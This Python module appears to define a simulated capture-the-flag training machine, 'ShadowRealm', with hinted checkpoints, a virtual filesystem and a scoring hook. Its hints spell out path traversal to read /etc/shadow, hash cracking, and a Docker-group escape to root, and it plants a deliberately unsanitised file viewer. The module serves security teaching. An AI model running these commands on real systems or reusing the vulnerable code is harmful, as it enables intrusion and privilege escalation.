"""ShadowRealm (box_04) - Medium Privesc Machine for FastTrack v4.0.

Teaches path traversal, credential extraction, hash cracking, and Docker
escape for privilege escalation.

Attack path:
  nmap -> gobuster -> path traversal via /view?file= ->
  /etc/shadow readable -> crack developer hash -> SSH ->
  user flag -> Docker group -> mount host fs -> root flag
"""

from core.checkpoint import Checkpoint, PentestPhase
from core.machine import Machine


class ReconPhase(PentestPhase):
    """Phase 1: Discover open services and enumerate the web application."""

    def __init__(self, machine_context):
        super().__init__("recon", machine_context)

    def _setup_checkpoints(self):
        self.checkpoints = [
            Checkpoint(
                id="recon.1",
                description="Scan the target for open ports",
                hint_tier_1="What tool discovers open ports?",
                hint_tier_2="Try: nmap -sC -sV 10.10.10.4",
                hint_tier_3="Run: nmap -sC -sV -O -T4 10.10.10.4",
                validation_fn=lambda state: state.get("port_scan_done", False),
                points=50,
                required_tools=["nmap"],
            ),
            Checkpoint(
                id="recon.2",
                description="Enumerate the web application",
                hint_tier_1="Use a directory brute-force tool.",
                hint_tier_2="Try: gobuster dir -u http://10.10.10.4 -w /usr/share/wordlists/dirb/common.txt",
                hint_tier_3="Look for hidden directories and interesting parameters.",
                validation_fn=lambda state: state.get("web_enumerated", False),
                points=30,
                required_tools=["gobuster"],
            ),
        ]

    def get_briefing(self):
        target = self.context.get("target_ip", "10.10.10.4")
        return (
            f"Target: {target}\n"
            "A web application is running on this host.\n"
            "Begin by scanning for open ports and enumerating directories."
        )


class EnumPhase(PentestPhase):
    """Phase 2: Discover path traversal and extract sensitive data."""

    def __init__(self, machine_context):
        super().__init__("enum", machine_context)

    def _setup_checkpoints(self):
        self.checkpoints = [
            Checkpoint(
                id="enum.1",
                description="Find the path traversal vulnerability",
                hint_tier_1="Look for URL parameters that accept file paths.",
                hint_tier_2="Try: curl 'http://10.10.10.4/view?file=../../etc/passwd'",
                hint_tier_3="The /view endpoint has no input sanitization, allowing traversal.",
                validation_fn=lambda state: state.get("lfi_found", False),
                points=75,
                required_tools=["curl"],
            ),
            Checkpoint(
                id="enum.2",
                description="Read /etc/shadow via path traversal",
                hint_tier_1="Try reading sensitive files with the traversal.",
                hint_tier_2="Try: curl 'http://10.10.10.4/view?file=../../etc/shadow'",
                hint_tier_3="The shadow file contains password hashes for cracking.",
                validation_fn=lambda state: state.get("shadow_readable", False),
                points=75,
                required_tools=["curl"],
            ),
            Checkpoint(
                id="enum.3",
                description="Identify the developer user",
                hint_tier_1="Check /etc/passwd for user information.",
                hint_tier_2="Look for non-system users with login shells.",
                hint_tier_3="The developer user has UID 1000 and a bash shell.",
                validation_fn=lambda state: state.get("user_identified", False),
                points=30,
            ),
        ]

    def get_briefing(self):
        return (
            "The web application has a file viewing feature.\n"
            "It may be vulnerable to path traversal (LFI).\n"
            "Your goal: extract sensitive files and identify users."
        )


class VulnAssessPhase(PentestPhase):
    """Phase 3: Crack credentials and find Docker group membership."""

    def __init__(self, machine_context):
        super().__init__("vuln_assess", machine_context)

    def _setup_checkpoints(self):
        self.checkpoints = [
            Checkpoint(
                id="vuln.1",
                description="Crack the developer password hash",
                hint_tier_1="Use hashcat or john to crack the shadow hash.",
                hint_tier_2="Try: hashcat -m 1800 shadow.txt /usr/share/wordlists/rockyou.txt",
                hint_tier_3="The developer password is a common dictionary word.",
                validation_fn=lambda state: state.get("hash_cracked", False),
                points=75,
            ),
            Checkpoint(
                id="vuln.2",
                description="Identify Docker group membership",
                hint_tier_1="Check what groups the developer user belongs to.",
                hint_tier_2="Try: id developer or groups developer",
                hint_tier_3="The developer user is in the docker group, which allows container escape.",
                validation_fn=lambda state: state.get("docker_group_found", False),
                points=50,
            ),
        ]

    def get_briefing(self):
        return (
            "You have extracted password hashes from /etc/shadow.\n"
            "Crack the developer's hash and check for dangerous group memberships.\n"
            "Docker group membership can lead to full root access."
        )


class ExploitPhase(PentestPhase):
    """Phase 4: SSH in and capture user flag."""

    def __init__(self, machine_context):
        super().__init__("exploit", machine_context)

    def _setup_checkpoints(self):
        self.checkpoints = [
            Checkpoint(
                id="exploit.1",
                description="SSH in as developer with cracked password",
                hint_tier_1="Use the cracked password to authenticate via SSH.",
                hint_tier_2="Try: ssh developer@10.10.10.4",
                hint_tier_3="Enter the cracked password when prompted.",
                validation_fn=lambda state: state.get("ssh_access", False),
                points=50,
                required_tools=["ssh"],
            ),
            Checkpoint(
                id="exploit.2",
                description="Read user.txt",
                hint_tier_1="Find the user flag on the filesystem.",
                hint_tier_2="Try: cat /home/developer/user.txt",
                hint_tier_3="The flag is in the developer user's home directory.",
                validation_fn=lambda state: state.get("user_flag_captured", False),
                points=50,
            ),
        ]

    def get_briefing(self):
        return (
            "You have cracked the developer's password.\n"
            "SSH into the machine and capture the user flag.\n"
            "Then look for privilege escalation vectors."
        )


class PrivescPhase(PentestPhase):
    """Phase 5: Escape Docker to get root."""

    def __init__(self, machine_context):
        super().__init__("privesc", machine_context)

    def _setup_checkpoints(self):
        self.checkpoints = [
            Checkpoint(
                id="privesc.1",
                description="Exploit Docker group to mount host filesystem",
                hint_tier_1="Docker group membership allows running containers.",
                hint_tier_2="Try: docker run -v /:/mnt --rm -it alpine chroot /mnt sh",
                hint_tier_3="Mount the host root filesystem and chroot into it.",
                validation_fn=lambda state: state.get("docker_escape", False),
                points=100,
            ),
            Checkpoint(
                id="privesc.2",
                description="Read root.txt via Docker escape",
                hint_tier_1="Read the root flag from the mounted filesystem.",
                hint_tier_2="Try: cat /mnt/root/root.txt",
                hint_tier_3="The flag is in /root/root.txt on the host.",
                validation_fn=lambda state: state.get("root_flag_captured", False),
                points=50,
            ),
        ]

    def get_briefing(self):
        return (
            "You have SSH access as developer.\n"
            "The developer user is in the docker group.\n"
            "Exploit this to escape the container and read root.txt."
        )


class ReportPhase(PentestPhase):
    """Phase 6: Document all findings."""

    def __init__(self, machine_context):
        super().__init__("report", machine_context)

    def _setup_checkpoints(self):
        self.checkpoints = [
            Checkpoint(
                id="report.1",
                description="Document the path traversal and Docker escape",
                hint_tier_1="Use the notebook to record your attack path.",
                hint_tier_2="Try: notebook add 'Path traversal to Docker escape'",
                hint_tier_3="Document the LFI, hash cracking, SSH access, and Docker escape.",
                validation_fn=lambda state: state.get("report_complete", False),
                points=50,
            ),
        ]

    def get_briefing(self):
        return (
            "Document your complete attack path:\n"
            "1. Path traversal (LFI) to read /etc/shadow\n"
            "2. Hash cracking and credential extraction\n"
            "3. SSH access and user flag\n"
            "4. Docker group escape to root"
        )


# ═══════════════════════════════════════════════════════════════════════════════
# MACHINE FACTORY
# ═══════════════════════════════════════════════════════════════════════════════

def create_machine():
    """Create the ShadowRealm machine instance."""
    machine = Machine(
        id="box_04",
        name="ShadowRealm",
        difficulty="medium",
        os_type="linux",
        description="Path traversal to credential leak to Docker escape.",
        attack_vectors=["misconfigurations", "sensitive_info"],
        target_ip="10.10.10.4",
        flag_user="FLAG{p4th_tr4v3rs4l_t0_sh4d0w}",
        flag_root="FLAG{d0ck3r_3sc4p3_t0_r00t}",
    )

    machine.services = {
        22: {"service": "ssh", "version": "OpenSSH 8.4p1"},
        80: {"service": "http", "version": "Apache/2.4.52 (Ubuntu)"},
    }

    machine.directories = {
        "/admin": {"status": 403, "size": 0},
        "/uploads": {"status": 200, "size": 0},
        "/images": {"status": 200, "size": 0},
        "/.git": {"status": 200, "size": 0},
    }

    machine.http_responses = {
        "http://10.10.10.4/": {
            "status": 200,
            "headers": {"Server": "Apache/2.4.52"},
            "body": "<html><h1>ShadowRealm Portal</h1><a href='/view?file=home'>View Files</a></html>",
        },
        "http://10.10.10.4/view?file=../../etc/passwd": {
            "status": 200,
            "headers": {},
            "body": (
                "root:x:0:0:root:/root:/bin/bash\n"
                "developer:x:1000:1000::/home/developer:/bin/bash"
            ),
        },
        "http://10.10.10.4/view?file=../../etc/shadow": {
            "status": 200,
            "headers": {},
            "body": (
                "root:$6$xyz$unscrabble:18000:0:99999:7:::\n"
                "developer:$6$abc$developerpass:18000:0:99999:7:::"
            ),
        },
    }

    machine.ssh_config = {
        "banner": "Ubuntu 22.04.3 LTS",
        "users": {
            "developer": {
                "password": "developerpass",
                "shell": "/bin/bash",
            },
        },
    }

    machine.attack_path.add_step("recon", "nmap reveals ports 22, 80")
    machine.attack_path.add_step("enum", "gobuster finds /admin, /uploads")
    machine.attack_path.add_step("enum", "path traversal via /view?file=../../etc/passwd")
    machine.attack_path.add_step("vuln_assess", "/etc/shadow readable via path traversal")
    machine.attack_path.add_step("exploit", "crack developer hash, SSH access, user flag")
    machine.attack_path.add_step("privesc", "Docker group membership, mount host fs, root flag")

    return machine


# ═══════════════════════════════════════════════════════════════════════════════
# FILESYSTEM SETUP
# ═══════════════════════════════════════════════════════════════════════════════

def setup_filesystem(fs):
    """Populate the target's virtual filesystem."""
    fs.touch("/", "etc", is_dir=True)
    fs.touch("/", "home", is_dir=True)
    fs.touch("/", "root", is_dir=True)
    fs.touch("/", "var", is_dir=True)
    fs.touch("/", "usr", is_dir=True)
    fs.touch("/", "tmp", is_dir=True)
    fs.touch("/", "opt", is_dir=True)

    fs.touch("/etc", "hostname", "shadowrealm")
    fs.touch(
        "/etc",
        "passwd",
        "root:x:0:0:root:/root:/bin/bash\n"
        "developer:x:1000:1000::/home/developer:/bin/bash\n"
        "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin",
    )
    fs.touch(
        "/etc",
        "shadow",
        "root:$6$rounds=656000$unscrabble$unscrabblehash:18000:0:99999:7:::\n"
        "developer:$6$rounds=656000$developer$developerpasshash:18000:0:99999:7:::",
        perms="-rw-r-----",
    )

    fs.touch("/home", "developer", is_dir=True)
    fs.touch("/home/developer", "user.txt", "FLAG{p4th_tr4v3rs4l_t0_sh4d0w}")
    fs.touch("/home/developer", ".bashrc", "# developer bashrc")
    fs.touch(
        "/home/developer",
        "docker-compose.yml",
        "version: '3'\nservices:\n"
        "  web:\n"
        "    image: apache:latest\n"
        "    volumes:\n"
        "      - /var/www/html:/usr/local/apache2/htdocs",
    )
    fs.touch("/home/developer", ".docker", is_dir=True)
    fs.touch(
        "/home/developer/.docker",
        "config.json",
        '{"auths":{"registry":{"auth":"dXNlcjpwYXNz"}}}',
    )

    fs.touch("/var", "www", is_dir=True)
    fs.touch("/var/www", "html", is_dir=True)
    fs.touch(
        "/var/www/html",
        "index.html",
        "<html><h1>ShadowRealm Portal</h1></html>",
    )
    fs.touch(
        "/var/www/html",
        "view.py",
        "#!/usr/bin/env python3\n"
        "import os\n"
        "def view_file(filename):\n"
        "    # VULNERABLE: no input sanitization\n"
        "    path = os.path.join('/var/www/html', filename)\n"
        "    with open(path) as f:\n"
        "        return f.read()",
    )
    fs.touch("/var/www/html", "uploads", is_dir=True)
    fs.touch("/var/www/html", "images", is_dir=True)

    fs.touch("/usr", "bin", is_dir=True)
    fs.touch(
        "/usr/bin",
        "docker",
        "#!/bin/bash\necho 'Docker version 24.0.7'",
        perms="-rwxr-xr-x",
    )

    fs.touch("/opt", "docker", is_dir=True)
    fs.touch(
        "/opt/docker",
        "Dockerfile",
        "FROM ubuntu:22.04\nRUN apt-get update && apt-get install -y python3",
    )

    fs.touch("/root", "root.txt", "FLAG{d0ck3r_3sc4p3_t0_r00t}", perms="-rw-------")

    fs.touch("/tmp", ".placeholder", "nothing")


# ═══════════════════════════════════════════════════════════════════════════════
# SHELL HOOK
# ═══════════════════════════════════════════════════════════════════════════════

def shell_hook(cmd, args, result, state, machine_context):
    """Intercept simulated shell commands and update state flags."""
    if cmd == "nmap":
        state["port_scan_done"] = True

    if cmd == "gobuster":
        state["web_enumerated"] = True

    if cmd == "curl":
        raw = " ".join(args)
        if ".." in raw and "passwd" in raw:
            state["lfi_found"] = True
            state["user_identified"] = True
        if ".." in raw and "shadow" in raw:
            state["shadow_readable"] = True
        if "10.10.10.4" in raw:
            state["web_enumerated"] = True

    if cmd in ("hashcat", "john"):
        state["hash_cracked"] = True

    if cmd == "id" and args:
        state["docker_group_found"] = True

    if cmd == "groups" and args:
        state["docker_group_found"] = True

    if cmd == "ssh":
        state["ssh_access"] = True

    if cmd == "cat" and args:
        if "user.txt" in args[0]:
            state["user_flag_captured"] = True
        if "root.txt" in args[0]:
            state["root_flag_captured"] = True

    if cmd == "docker":
        raw = " ".join(args)
        if "run" in raw and "v /" in raw:
            state["docker_escape"] = True

    if cmd == "notebook" and args and args[0] == "add":
        state["report_complete"] = True
